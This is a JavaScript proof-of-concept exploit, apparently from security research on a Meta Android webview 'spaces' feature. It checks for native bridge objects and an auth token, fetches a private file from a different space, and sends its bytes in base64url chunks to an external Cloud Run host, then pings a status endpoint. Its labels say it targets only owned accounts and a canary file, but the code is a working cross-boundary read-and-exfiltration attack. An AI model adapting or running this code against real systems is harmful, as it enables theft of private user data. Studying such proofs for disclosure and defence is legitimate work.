/* OWNED_FRESH_NATURAL_CROSS_SPACE_READ_V2_20261203 */
(async () => {
  if (window.__ownedFreshNaturalCrossSpaceReadV220261203) return;
  window.__ownedFreshNaturalCrossSpaceReadV220261203 = true;
  const values = {bridge:false, nonce:false, current:false, distinct:false,
    status:"pending", originalLength:0, sentLength:0, digest:"pending",
    planned:0, sent:0, resolved:true, statusDispatched:false, complete:false,
    error:"none"};
  const panel = document.createElement("pre");
  panel.id = "owned-fresh-natural-cross-space-read-proof";
  panel.style.cssText = "position:fixed;z-index:2147483647;left:12px;right:12px;top:12px;max-height:84vh;overflow:auto;margin:0;padding:16px;border:4px solid #ef4444;border-radius:12px;background:#2b0808;color:#fff;font:700 13px/1.45 monospace;white-space:pre-wrap;overflow-wrap:anywhere";
  const render = () => {
    panel.textContent = ["OWNED_FRESH_NATURAL_CROSS_SPACE_READ_V2_20261203",
      "ownedAccountDeviceSpacesAndReceiverOnly=true",
      "rawCredentialOrPrivateBytesDisplayedOrStored=false",
      "remoteExecution=1",
      "nativeActionBridgePresent=" + values.bridge,
      "bridgeNoncePresent=" + values.nonce,
      "currentSpaceIdentityPresent=" + values.current,
      "fixedDistinctPrivateTarget=" + values.distinct,
      "crossSpaceStatus=" + values.status,
      "crossSpaceOriginalLength=" + values.originalLength,
      "boundedSentLength=" + values.sentLength,
      "boundedSentSha256=" + values.digest,
      "fragmentsPlanned=" + values.planned,
      "fragmentsDispatched=" + values.sent,
      "allDirectFetchesResolved=" + values.resolved,
      "receiverStatusDispatched=" + values.statusDispatched,
      "directExternalDeliveryComplete=" + values.complete,
      "error=" + values.error].join("\n");
    if (!panel.isConnected && document.documentElement) document.documentElement.appendChild(panel);
  };
  const b64u = bytes => {
    let text = "";
    for (let i = 0; i < bytes.length; i += 8192)
      text += String.fromCharCode(...bytes.subarray(i, i + 8192));
    return btoa(text).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/g, "");
  };
  const sha256 = async bytes => {
    const digest = await crypto.subtle.digest("SHA-256", bytes);
    return Array.from(new Uint8Array(digest), b => b.toString(16).padStart(2, "0")).join("");
  };
  render();
  await new Promise(resolve => setTimeout(resolve, 1500));
  values.bridge = typeof window._fwaSpacesActionResponse?.sendRequest === "function";
  values.nonce = typeof window.__fbAndroidBridgeAuthToken === "string" && window.__fbAndroidBridgeAuthToken.length > 0;
  const current = (location.pathname.match(/^\/spaces\/v2\/([^/]+)/) || [])[1] || "";
  values.current = Boolean(current);
  values.distinct = Boolean(current && current !== "owned-action-context-shape-20261203");
  render();
  try {
    if (!values.bridge || !values.nonce || !values.distinct) throw new Error("Precondition");
    const response = await fetch("/spaces/v2/owned-action-context-shape-20261203/assets/private-canary.bin" + "?owned_fresh_read=" + Date.now(), {
      method:"GET", credentials:"omit", cache:"no-store"
    });
    values.status = String(response.status);
    if (response.status !== 200) throw new Error("TargetStatus");
    const all = new Uint8Array(await response.arrayBuffer());
    const bytes = all.slice(0, 65536);
    values.originalLength = all.length;
    values.sentLength = bytes.length;
    values.digest = await sha256(bytes);
    values.planned = Math.ceil(bytes.length / 1024);
    render();
    for (let i = 0; i < values.planned; i++) {
      const chunk = bytes.subarray(i * 1024, Math.min(bytes.length, (i + 1) * 1024));
      const url = "https://meta-natural-get-e2e-20261202-qtq2bs7swa-an.a.run.app" + "/__owned_sentinel_alpn_authority/f2ff62afb333b45535a7a85b/" + i + "/" + b64u(chunk);
      try {
        await fetch(url, {method:"GET", mode:"no-cors", credentials:"omit", cache:"no-store"});
        values.sent = i + 1;
      } catch (error) {
        values.resolved = false;
        throw error;
      }
      render();
    }
    const statusUrl = "https://meta-natural-get-e2e-20261202-qtq2bs7swa-an.a.run.app" + "/status-sentinel-alpn/f2ff62afb333b45535a7a85b?total=" + values.planned + "&sha256=" + encodeURIComponent(values.digest);
    await fetch(statusUrl, {method:"GET", mode:"no-cors", credentials:"omit", cache:"no-store"});
    values.statusDispatched = true;
    values.complete = values.status === "200" && values.sent === values.planned && values.resolved;
  } catch (error) {
    values.error = String(error?.name || "Error");
  }
  render();
})();
